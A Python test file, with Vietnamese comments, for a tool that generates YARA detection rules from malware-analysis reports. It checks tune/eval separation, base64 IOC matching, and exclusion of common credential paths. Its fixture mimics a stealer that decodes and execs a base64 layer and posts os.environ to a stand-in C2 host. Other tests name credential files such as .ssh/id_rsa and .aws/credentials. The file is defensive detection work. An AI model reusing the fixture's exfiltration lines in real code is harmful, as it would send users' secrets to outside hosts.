"""Test luật YARA dựng sau báo cáo: tách bộ chỉnh / bộ chấm, chuỗi base64, meta, so với luật chỉ có IOC."""

from __future__ import annotations

import base64
import json
from pathlib import Path

import pytest

from agent.yara_post import build_rule, run_post_yara
from eval.metrics import _yara_compare
from tools.registry import Registry, ToolResult, tool_config_from

URL = "http://beacon.c2-test.xyz/c"
CODE = f"""import base64, os, requests
goi_ve = '{URL}'
du_lieu = dict(os.environ)
exec(base64.b64decode(lop_mot))
requests.post(goi_ve, data=du_lieu)
tep_tam = os.path.join(thu_muc, ten_may)
subprocess.Popen([tep_tam, ten_may])
"""


def _report(**kw):
    return {"package": {"name": "x", "version": "1", "sha256": "ab" * 32},
            "family": {"name": "ho_a", "behavior_type": "stealer"}, "iocs": [{"type": "url", "value": URL}],
            "behaviors": [{"evidence": {"tool": "semgrep_scan", "file": "x.py", "line": 5}}], **kw}


class FakeReg:
    """Bộ tune bắt luật mức 1 báo nhầm nên phải siết; bộ eval trả số khác hẳn."""

    def __init__(self, tune: bool = True):
        self.calls, self.tune = [], tune

    def call(self, name, inp):
        self.calls.append(inp)
        if inp.get("dataset") == "tune":
            strict = "$near" not in inp["rule"]
            return ToolResult(True, {"dataset": "tune" if self.tune else "eval", "tpr": 1.0, "fpr": 0.0 if strict else 0.2,
                                     "meets_target": strict}, 1)
        return ToolResult(True, {"dataset": "eval", "tpr": 0.5, "fpr": 0.0, "tpr_other": 0.0, "meets_target": False}, 1)


def _pkg(root: Path, text: str = CODE) -> Path:
    root.mkdir(parents=True)
    (root / "x.py").write_text(text, encoding="utf-8")
    return root


def test_reported_numbers_come_from_eval_and_are_not_tuned_on(tmp_path):
    reg, r = FakeReg(), _report()
    st = run_post_yara(reg, r, _pkg(tmp_path / "p"))
    assert st["levels"] == [1, 0] and st["tuned_on"] == "tune" and st["tune"] == {"tpr": 1.0, "fpr": 0.0}
    assert r["yara_test"] == {"tpr": 0.5, "fpr": 0.0} and not st["meets_target"]
    # 2 lần chỉnh, 1 lần chấm luật cuối, 1 lần chấm luật chỉ IOC; không chỉnh tiếp dù số eval thấp.
    assert [c.get("dataset") for c in reg.calls] == ["tune", "tune", None, None]
    assert reg.calls[2]["rule"] == r["yara_rule"] and "$code" not in reg.calls[3]["rule"]
    assert all(c["family"] == "ho_a" and c["behavior"] == "stealer" for c in reg.calls)


def test_without_tune_set_says_so(tmp_path):
    st = run_post_yara(FakeReg(tune=False), _report(), _pkg(tmp_path / "p"))
    assert st["tuned_on"] == "eval" and "lạc quan" in st["warning"]


def test_meta_and_base64_only_for_network_iocs():
    r = _report(iocs=[{"value": URL}, {"value": "/home/user/.ssh/id_rsa"}])
    rule = build_rule(r)
    assert all(f"{k} = " in rule for k in ("description", "author", "date", "hash")) and "ab" * 32 in rule
    assert '$ioc0_b64 = "beacon.c2-test.xyz" base64' in rule and "$ioc1_b64" not in rule


def test_ioc_ben_xep_truoc_va_dich_vu_chung_giu_ca_url():
    from agent.yara_post import collect
    hook = "https://discord.com/api/webhooks/1/abc"
    got = collect(_report(iocs=[{"type": "path", "value": "/tmp/java-x"}, {"type": "url", "value": hook}, {"type": "url", "value": URL},
                                {"type": "domain", "value": "beacon.c2-test.xyz"}, {"type": "domain", "value": "discord.com"}]))["ioc"]
    assert got == ["beacon.c2-test.xyz", hook, "/tmp/java-x"]


def test_luat_phai_khop_goi_nguon(tmp_path):
    """Địa chỉ chỉ có trong lớp đã giải mã: luật dựa vào nó không khớp gói nguồn thì phải nới, dù bộ tune báo đạt."""
    class Reg:
        def call(self, name, inp):
            ok = "$near" in inp["rule"]
            return ToolResult(True, {"dataset": inp.get("dataset", "eval"), "tpr": 1.0, "fpr": 0.0, "meets_target": True, "current_package": {"matched": ok}}, 1)
    root = _pkg(tmp_path / "p", CODE.replace(URL, "an"))
    rep = _report()
    st = run_post_yara(Reg(), rep, root)
    assert st["status"] == "ok" and "$near" in rep["yara_rule"] and "c2-test" not in rep["yara_rule"]


def test_khong_dung_chuoi_chung(tmp_path):
    """Đường dẫn hệ thống, dòng mã chung và lời gọi API không được tự làm nên luật."""
    from agent.yara_post import collect
    root = _pkg(tmp_path / "p", "r = subprocess.run(\nopen('/etc/passwd')\nexec(x)\n")
    rep = _report(iocs=[{"type": "path", "value": "/etc/passwd"}], behaviors=[{"evidence": {"file": "x.py", "line": 1}}])
    assert collect(rep, root) == {"ioc": [], "code": [], "near": []}
    assert run_post_yara(FakeReg(), rep, root)["status"] == "skipped"


def test_ioc_trong_lop_ma_giau_thay_bang_doan_ma_giau(tmp_path):
    yara = pytest.importorskip("yara")
    blob = base64.b64encode(bytes(range(256))).decode()
    root = _pkg(tmp_path / "p", f"exec(giai('{blob}'))\n")
    rep = _report(iocs=[{"type": "url", "value": URL, "evidence": {"file": "x.py", "line": 1}}], behaviors=[])
    rule = build_rule(rep, root, level=0)
    assert "c2-test" not in rule and yara.compile(source=rule).match(data=(root / "x.py").read_bytes())


def test_file_dai_khong_lay_dong_xung_quanh(tmp_path):
    """Gói giả mạo chép cả thư viện thật: dòng quanh chỗ độc là mã sạch, đưa vào luật thì bắt nhầm gói thật."""
    from agent.yara_post import collect
    root = _pkg(tmp_path / "p", CODE + "".join(f"bien_{i} = ham_thu_vien({i})\n" for i in range(400)))
    assert collect(_report(), root)["near"] == []


def test_real_yara_matches_encoded_ioc():
    yara = pytest.importorskip("yara")
    rules = yara.compile(source=build_rule(_report(), ioc_only=True), includes=False)
    for prefix in (b"", b"a", b"ab"):        # lệch 0, 1, 2 byte trong khối base64
        enc = base64.b64encode(prefix + URL.encode() + b"')")
        assert rules.match(data=b"exec(b64decode('" + enc + b"'))")
    assert rules.match(data=URL.upper().encode()) and not rules.match(data=b"http://example.org/")


def test_real_yara_all_levels_compile(tmp_path):
    yara = pytest.importorskip("yara")
    root = _pkg(tmp_path / "p", CODE + "exec(\"dữ liệu\\x41\")\t; requests.post(u, os.environ)\n")
    for level in range(3):
        rule = build_rule(_report(), root, level=level)
        assert yara.compile(source=rule, includes=False).match(data=(root / "x.py").read_bytes()), rule


def test_real_tool_uses_separate_sets(tmp_path):
    pytest.importorskip("yara")
    d = tmp_path / "data"
    variant = CODE.replace(URL, "http://other.c2-test.xyz/z")
    for sset, texts in {"malicious": {"src": CODE, "bt": variant}, "benign": {"ok": "print(1)\n"},
                        "train/malicious": {"t1": variant}, "train/benign": {"ok2": "print(2)\n"}}.items():
        for n, t in texts.items():
            _pkg(d / sset / n, t)
    for gt, names in {"ground_truth": ("src", "bt"), "train/ground_truth": ("t1",)}.items():
        (d / gt).mkdir(parents=True)
        for n in names:
            (d / gt / f"{n}.json").write_text(json.dumps({"family": {"name": "ho_a", "behavior_type": "stealer"}}), encoding="utf-8")
    cfg = {"tools": {"yara": {"malicious_dir": str(d / "malicious"), "benign_dir": str(d / "benign"),
                              "tune_malicious_dir": str(d / "train/malicious"), "tune_benign_dir": str(d / "train/benign"),
                              "tune_ground_truth": str(d / "train/ground_truth")}},
           "paths": {"ground_truth": str(d / "ground_truth")}}
    root = d / "malicious" / "src"
    reg = Registry(root, tool_config={"yara_generate_test": tool_config_from(cfg)["yara_generate_test"]})
    r = _report()
    st = run_post_yara(reg, r, root)
    assert st["tuned_on"] == "tune" and st["family_filter"] == "ho_a"
    assert r["yara_test"] == {"tpr": 1.0, "fpr": 0.0} and st["tpr_other"] == 1.0 and st["other_total"] == 1
    # Biến thể đổi URL: luật chỉ có IOC chỉ bắt được chính mẫu nguồn.
    assert st["ioc_only"] == {"tpr": 0.5, "fpr": 0.0, "tpr_other": 0.0}


def test_compare_uses_same_reports():
    rows = [{"tpr": 1.0, "fpr": 0.0, "tpr_other": 1.0, "ioc_only": {"tpr": 0.5, "fpr": 0.0, "tpr_other": 0.0}},
            {"tpr": 0.0, "fpr": 0.0, "tpr_other": None, "ioc_only": {}}]
    c = _yara_compare(rows)
    assert c["full"]["tpr"] == {"mean": 1.0, "n": 1} and c["ioc_only"]["tpr_other"]["mean"] == 0.0


def test_long_discord_webhook_is_kept():
    """Webhook Discord thật dài 121 ký tự; ngưỡng 120 cũ làm luật suyo mất IOC (log 24/12)."""
    hook = "https://discord.com/api/webhooks/" + "1" * 19 + "/" + "a" * 68
    assert len(hook) == 121
    rule = build_rule(_report(iocs=[{"type": "webhook", "value": hook}]))
    assert f'$ioc0 = "{hook}"' in rule and "$ioc0_b64" in rule


def test_common_credential_paths_never_make_a_rule():
    """Lượt chính thức 31/12: `.ssh/known_hosts` trong luật làm bắt nhầm paramiko, plumbum, execnet."""
    common = [".ssh/known_hosts", ".ssh/id_rsa", "~/.ssh/id_ed25519.pub", ".aws/credentials", ".kube/config", ".git-credentials", "/root/.ssh/authorized_keys"]
    rule = build_rule(_report(iocs=[{"type": "path", "value": v} for v in common] + [{"type": "url", "value": URL}]))
    assert "c2-test.xyz" in rule and not any(v in rule for v in common)
    assert "/tmp/.ssh/x9_loader" in build_rule(_report(iocs=[{"type": "path", "value": "/tmp/.ssh/x9_loader"}]))
